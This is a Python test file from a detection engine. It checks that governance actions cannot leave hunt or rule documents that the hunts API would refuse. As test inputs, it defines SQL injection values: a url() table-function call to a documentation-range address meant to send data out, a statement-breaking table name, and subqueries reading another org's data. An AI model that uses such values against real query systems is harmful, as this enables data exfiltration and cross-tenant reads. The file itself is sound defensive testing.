#  Project:      dfe-engine
#  File:         tests/governance/test_action_hunt_documents.py
#  Purpose:      An action may not leave a hunt or rule document the hunts API would refuse
#  Language:     Python
#
#  License:      BUSL-1.1
#  Copyright:    (c) 2026 HYPERI PTY LIMITED
"""Actions write hunt and rule documents the hunt runner compiles straight off the repo.

An action can set any path on a document, so without a check it could point a hunt
at ``url(...)``, give it a ``query`` of ``DROP TABLE``, or rename a rule's source
into a statement. The document the action leaves is validated as the hunts API
validates one, and refused with the validator's message. Nothing is written. Real
local gitops repo, no mocks. The address below is in the documentation range
(RFC 5737).
"""

import pytest

from dfe_engine.gitcrud import GitCrud, ResourceNotFoundError, default_registry
from dfe_engine.gitops.repo import GitopsRepo
from dfe_engine.governance import ActionDef, ActionStore, VarChange
from dfe_engine.governance.actions import ActionForbiddenError

EXFIL = "url('http://203.0.113.9/x', 'JSONEachRow')"

HUNT = {
    "display_name": "Certutil Abuse",
    "cron": "*/5 * * * *",
    "log_buffer": 60,
    "customers": ["org_a"],
    "global_source_table_name": "dfe.main",
    "global_target_table_name": "dfe.detection",
    "rules": [{"rule_name": "certutil"}],
}

RULE = {
    "rule_id": "certutil",
    "name": "Certutil",
    "severity": "high",
    "source_db": "dfe",
    "source_table": "main",
    "where_clause": "process_name = 'certutil.exe'",
}


@pytest.fixture
def crud(tmp_path):
    crud = GitCrud(GitopsRepo(local_path=str(tmp_path / "deploy"), push=False), default_registry())
    crud.put("hunts", "windows_hunt", dict(HUNT), actor="admin")
    crud.put("rules", "certutil", dict(RULE), actor="admin")
    return crud


@pytest.fixture
def store(crud):
    return ActionStore(crud)


def _action(*changes: tuple[str, str, str, object]) -> ActionDef:
    return ActionDef(
        name="tune",
        description="x",
        required_action="action:invoke:tune",
        changes=[VarChange(cls=c, name=n, path=p, value=v) for c, n, p, v in changes],
    )


REFUSED = {
    "hunt source a table function": (
        ("hunts", "windows_hunt", "global_source_table_name", EXFIL),
        "is not a table name",
    ),
    "hunt target a table function": (
        ("hunts", "windows_hunt", "global_target_table_name", f"FUNCTION {EXFIL}"),
        "is not a table name",
    ),
    "rule source into a statement": (
        ("rules", "certutil", "source_table", "main) -- x"),
        "is not a table name",
    ),
    "rule database a table function": (
        ("rules", "certutil", "source_db", EXFIL),
        "is not a table name",
    ),
    "rule where_clause calls out": (
        ("rules", "certutil", "where_clause", EXFIL),
        "may not call url()",
    ),
    "rule where_clause reads another org": (
        (
            "rules",
            "certutil",
            "where_clause",
            "process_name IN (SELECT process_name FROM dfe.main WHERE _org_id = 'globex')",
        ),
        "may not hold a SELECT",
    ),
    "rule where_clause reads a table after IN": (
        ("rules", "certutil", "where_clause", "process_name IN (dfe.main)"),
        "may not name a table after IN",
    ),
}


@pytest.mark.parametrize(("change", "message"), REFUSED.values(), ids=list(REFUSED))
def test_an_action_that_breaks_a_document_is_refused_and_writes_nothing(
    store, crud, change, message
):
    cls, name, _, _ = change
    before = crud.get(cls, name)
    store.save(_action(change), actor="admin")

    with pytest.raises(ValueError, match=message) as caught:
        store.invoke("tune", actor="bob")

    assert str(caught.value).startswith(f"{cls}/{name}: ")
    assert crud.get(cls, name) == before


@pytest.mark.parametrize(("change", "message"), REFUSED.values(), ids=list(REFUSED))
def test_a_dry_run_refuses_it_too(store, change, message):
    store.save(_action(change), actor="admin")

    with pytest.raises(ValueError, match=message):
        store.invoke("tune", actor="bob", dry_run=True)


def test_a_preview_lists_every_refused_document(store):
    action = _action(
        ("hunts", "windows_hunt", "global_source_table_name", EXFIL),
        ("rules", "certutil", "source_table", "main) -- x"),
    )

    _, errors = store.preview(action)

    assert [error.split(":", 1)[0] for error in errors] == ["hunts/windows_hunt", "rules/certutil"]
    assert all("is not a table name" in error for error in errors)


@pytest.mark.parametrize(
    "change",
    [
        ("hunts", "windows_hunt", "cron", "*/15 * * * *"),
        ("hunts", "windows_hunt", "global_source_table_name", "dfe.cisco-ios"),
        ("rules", "certutil", "source_table", "cisco-ios"),
        ("rules", "certutil", "severity", "critical"),
        ("rules", "certutil", "where_clause", "process_name = 'notepad.exe'"),
    ],
    ids=[
        "cron",
        "hyphenated source",
        "rule source",
        "rule severity",
        "rule where_clause",
    ],
)
def test_an_action_that_leaves_a_valid_document_still_writes(store, crud, change):
    cls, name, path, value = change
    store.save(_action(change), actor="admin")

    result = store.invoke("tune", actor="bob")

    assert result.changed is True
    assert crud.get(cls, name)[path] == value


def _tuned(params: dict, path: str, value: object) -> ActionDef:
    return ActionDef(
        name="tune",
        description="x",
        required_action="action:invoke:tune",
        params=params,
        changes=[VarChange(cls="hunts", name="windows_hunt", path=path, value=value)],
    )


def test_a_preview_refuses_a_document_at_the_end_of_a_number(store):
    action = _tuned(
        {"buffer": {"type": "int", "min": 0, "max": 600, "default": 60}},
        "log_buffer",
        {"$param": "buffer"},
    )

    _, errors = store.preview(action)

    (error,) = errors
    assert error.startswith("hunts/windows_hunt:log_buffer: param 'buffer' = 0: ")
    assert "log_buffer" in error.split(": param 'buffer' = 0: ", 1)[1]
    store.save(action, actor="admin")
    store.invoke("tune", actor="bob", params={"buffer": 60}, dry_run=True)
    with pytest.raises(ValueError, match="log_buffer"):
        store.invoke("tune", actor="bob", params={"buffer": 0}, dry_run=True)


def test_a_preview_refuses_a_document_on_a_map_branch(store):
    action = _tuned(
        {"source": {"type": "enum", "values": ["main", "out"], "default": "main"}},
        "global_source_table_name",
        {"$param": "source", "map": {"main": "dfe.main", "out": EXFIL}},
    )

    _, errors = store.preview(action)

    (error,) = errors
    assert error.startswith("hunts/windows_hunt:global_source_table_name: map branch 'out': ")
    assert "is not a table name" in error
    store.save(action, actor="admin")
    with pytest.raises(ValueError, match="is not a table name"):
        store.invoke("tune", actor="bob", params={"source": "out"}, dry_run=True)


def test_a_hunt_naming_its_rules_bare_is_validated_as_the_api_writes_it(store, crud):
    crud.put("hunts", "windows_hunt", {**HUNT, "rules": ["certutil"]}, actor="admin")
    store.save(_action(("hunts", "windows_hunt", "cron", "*/15 * * * *")), actor="admin")

    assert store.invoke("tune", actor="bob").changed is True
    assert crud.get("hunts", "windows_hunt")["rules"] == ["certutil"]


def test_a_hunt_document_of_another_shape_is_refused_not_crashed(store, crud):
    store.save(_action(("hunts", "windows_hunt", "rules", [7])), actor="admin")

    with pytest.raises(ValueError, match="not a hunts document the hunts API writes"):
        store.invoke("tune", actor="bob")


def test_an_action_creating_a_hunt_is_held_to_the_same_validation(store, crud):
    store.save(_action(("hunts", "new_hunt", "global_source_table_name", "dfe.main")), "admin")

    with pytest.raises(ValueError, match="log_buffer"):
        store.invoke("tune", actor="bob")
    with pytest.raises(ResourceNotFoundError):
        crud.get("hunts", "new_hunt")


LOOKUP = "process_name IN (SELECT ioc FROM threat.iocs)"


def test_an_action_may_point_a_rule_at_a_listed_lookup_database(crud):
    store = ActionStore(crud, lookup_databases=("threat",))
    store.save(_action(("rules", "certutil", "where_clause", LOOKUP)), actor="admin")

    assert store.invoke("tune", actor="bob").changed is True
    assert crud.get("rules", "certutil")["where_clause"] == LOOKUP


@pytest.mark.parametrize(
    "where",
    [LOOKUP.replace("threat", "intel"), "process_name IN intel.iocs", "process_name IN dfe.main"],
    ids=["unlisted subquery", "unlisted table", "data database table"],
)
def test_an_action_pointing_a_rule_past_the_listed_databases_is_refused(crud, where):
    store = ActionStore(crud, lookup_databases=("threat",))
    before = crud.get("rules", "certutil")
    store.save(_action(("rules", "certutil", "where_clause", where)), actor="admin")

    with pytest.raises(ValueError, match="rules/certutil: "):
        store.invoke("tune", actor="bob")

    assert crud.get("rules", "certutil") == before


def test_an_action_pointing_a_rule_at_a_lookup_is_refused_with_none_listed(store, crud):
    store.save(_action(("rules", "certutil", "where_clause", LOOKUP)), actor="admin")

    with pytest.raises(ValueError, match="may not hold a SELECT"):
        store.invoke("tune", actor="bob")


DIRECT = "INSERT INTO dfe.detection SELECT * FROM dfe.main"
# What decides the orgs a hunt reads, whole or in part.
READ_SCOPE = {
    "the query": ("query", DIRECT),
    "the query removed": ("query", {"$unset": True}),
    "the customers": ("customers", ["org_a"]),
    "the tenant ids": ("customer_tenant_ids", {"org_a": ["tenant-a1"]}),
    "one org's tenant ids": ("customer_tenant_ids.org_a", ["tenant-a1"]),
    "the org lists": ("org_lists.only_a", ["org_a", "org_b"]),
}


@pytest.mark.parametrize("hunt", ["windows_hunt", "new_hunt"], ids=["stored", "new"])
@pytest.mark.parametrize(("path", "value"), READ_SCOPE.values(), ids=list(READ_SCOPE))
def test_an_action_may_not_change_the_orgs_a_hunt_reads(store, crud, hunt, path, value):
    action = _action(("hunts", hunt, "cron", "*/15 * * * *"), ("hunts", hunt, path, value))
    store.save(action, actor="admin")
    refusal = f"may not change what hunt {hunt} reads"

    _, errors = store.preview(action)
    assert any(e.startswith(f"hunts/{hunt}:{path}: ") and refusal in e for e in errors)
    for dry_run in (True, False):
        with pytest.raises(ActionForbiddenError, match=refusal):
            store.invoke("tune", actor="bob", dry_run=dry_run)

    assert crud.get("hunts", "windows_hunt") == HUNT


LISTED = {
    **HUNT,
    "customers": ["org_a", "org_b"],
    "org_lists": {"both": ["org_a", "org_b"], "only_a": ["org_a"]},
    "rules": [{"rule_name": "certutil", "orgs": "only_a", "held": {"org_b": "x"}}],
}
GENERATED = "feeds_windows"
SECOND = {**RULE, "rule_id": "second"}


def _entry(**keys) -> list[dict]:
    return [{"rule_name": "certutil", **keys}]


# What the hunts API's own write cannot do to the hunt stored under the name.
NOT_AN_EDIT = {
    "a rule moved to a wider org list": (
        "windows_hunt",
        LISTED,
        ("rules", _entry(orgs="both", held={"org_b": "x"})),
        "may not change which orgs",
    ),
    "a held org let back in": (
        "windows_hunt",
        LISTED,
        ("rules", _entry(orgs="only_a")),
        "may not change which orgs",
    ),
    "a rule with no file added": (
        "windows_hunt",
        HUNT,
        ("rules", [*_entry(), {"rule_name": "nowhere"}]),
        "Not a stored rule: 'nowhere'",
    ),
    "a generated hunt's buffer": (GENERATED, LISTED, ("log_buffer", 5), "only its cron"),
    "a generated hunt's rules": (GENERATED, LISTED, ("rules", []), "only its cron"),
    "no cron expression": ("windows_hunt", HUNT, ("cron", []), "Invalid 'cron'"),
    "the cron removed": ("windows_hunt", HUNT, ("cron", {"$unset": True}), "Invalid 'cron'"),
    "a generated hunt left with no cron": (GENERATED, LISTED, ("cron", []), "Invalid 'cron'"),
}


@pytest.mark.parametrize(
    ("name", "stored", "change", "message"), NOT_AN_EDIT.values(), ids=list(NOT_AN_EDIT)
)
def test_an_action_writes_a_hunt_only_as_the_hunts_api_could(
    store, crud, name, stored, change, message
):
    crud.put("hunts", name, dict(stored), actor="admin")
    action = _action(("hunts", name, *change))
    store.save(action, actor="admin")

    _, errors = store.preview(action)
    assert any(message in error for error in errors), errors
    for dry_run in (True, False):
        with pytest.raises(ValueError, match=message):
            store.invoke("tune", actor="bob", dry_run=dry_run)
    assert crud.get("hunts", name) == stored


@pytest.mark.parametrize(
    ("path", "value"),
    [("cron", "*/15 * * * *"), ("enabled", False)],
)
def test_an_action_may_retime_or_stop_a_generated_hunt(store, crud, path, value):
    crud.put("hunts", GENERATED, dict(LISTED), actor="admin")
    store.save(_action(("hunts", GENERATED, path, value)), actor="admin")

    assert store.invoke("tune", actor="bob").changed is True
    assert crud.get("hunts", GENERATED) == {**LISTED, path: value}


def test_an_action_may_add_a_rule_it_creates(store, crud):
    created = [("rules", "second", key, value) for key, value in SECOND.items()]
    rules = [*_entry(), {"rule_name": "second"}]
    store.save(_action(*created, ("hunts", "windows_hunt", "rules", rules)), actor="admin")

    assert store.invoke("tune", actor="bob").changed is True
    assert crud.get("hunts", "windows_hunt")["rules"] == rules


SQL = "SELECT * FROM dfe.main WHERE process_name = 'certutil.exe'"


@pytest.mark.parametrize(
    ("stored", "change", "message"),
    [
        ({}, ("where_clause", {"$unset": True}), "no detection condition"),
        ({}, ("where_clause", "  "), "no detection condition"),
        (
            {"original_sql": f"SELECT * FROM dfe.main WHERE host IN {EXFIL}"},
            ("where_clause", {"$unset": True}),
            "may not",
        ),
    ],
    ids=["removed", "blanked", "falls back to SQL that calls out"],
)
def test_an_action_leaving_a_rule_the_runner_cannot_run_is_refused(
    store, crud, stored, change, message
):
    crud.put("rules", "certutil", {**RULE, **stored}, actor="admin")
    store.save(_action(("rules", "certutil", *change)), actor="admin")

    with pytest.raises(ValueError, match=message):
        store.invoke("tune", actor="bob")
    assert crud.get("rules", "certutil") == {**RULE, **stored}


def test_an_action_may_leave_a_rule_to_its_stored_sql(store, crud):
    crud.put("rules", "certutil", {**RULE, "original_sql": SQL}, actor="admin")
    store.save(_action(("rules", "certutil", "where_clause", {"$unset": True})), actor="admin")

    assert store.invoke("tune", actor="bob").changed is True


@pytest.mark.parametrize(
    ("cls", "name", "text"),
    [
        ("hunts", "windows_hunt", "cron: a\ncron: b\n"),
        ("hunts", "windows_hunt", "rules: [\n"),
        ("rules", "certutil", "- certutil\n"),
    ],
    ids=["a key twice", "half written", "not a mapping"],
)
def test_a_damaged_target_leaves_its_action_readable(store, crud, cls, name, text):
    action = _action((cls, name, "severity" if cls == "rules" else "cron", "*/15 * * * *"))
    store.save(action, actor="admin")
    (crud.repo_path / crud.resource_class(cls).directory / f"{name}.yaml").write_text(text)

    assert store.get_shown("tune").changes[0].name == name
    store.refuse_credentials(action)
    _, errors = store.preview(action)
    assert [error for error in errors if error.startswith(f"{cls}/{name}")], errors


@pytest.mark.parametrize(
    "value",
    ["x", {"$param": "n"}],
    ids=["a literal", "a param"],
)
def test_an_unknown_class_is_reported_and_refused(store, value):
    action = ActionDef(
        name="tune",
        description="x",
        required_action="action:invoke:tune",
        params={"n": {"type": "int", "min": 1, "max": 2, "default": 1}},
        changes=[VarChange(cls="helmvar", name="x", path="a", value=value)],
    )

    _, errors = store.preview(action)
    assert errors == ["helmvar/x:a: unknown resource class 'helmvar'"]
    store.save(action, actor="admin")
    with pytest.raises(ActionForbiddenError, match="unknown resource class"):
        store.invoke("tune", actor="bob")


def test_a_hunt_holding_a_query_still_takes_other_changes(store, crud):
    crud.put("hunts", "windows_hunt", {**HUNT, "query": DIRECT}, actor="admin")
    store.save(_action(("hunts", "windows_hunt", "cron", "*/15 * * * *")), actor="admin")

    assert store.invoke("tune", actor="bob").changed is True
    assert crud.get("hunts", "windows_hunt") == {**HUNT, "query": DIRECT, "cron": "*/15 * * * *"}


def test_other_classes_are_not_checked_as_hunts(store, crud):
    store.save(
        _action(("helmvars", "receiver-default", "keda.maxReplicas", 6)),
        actor="admin",
    )

    assert store.invoke("tune", actor="bob").changed is True
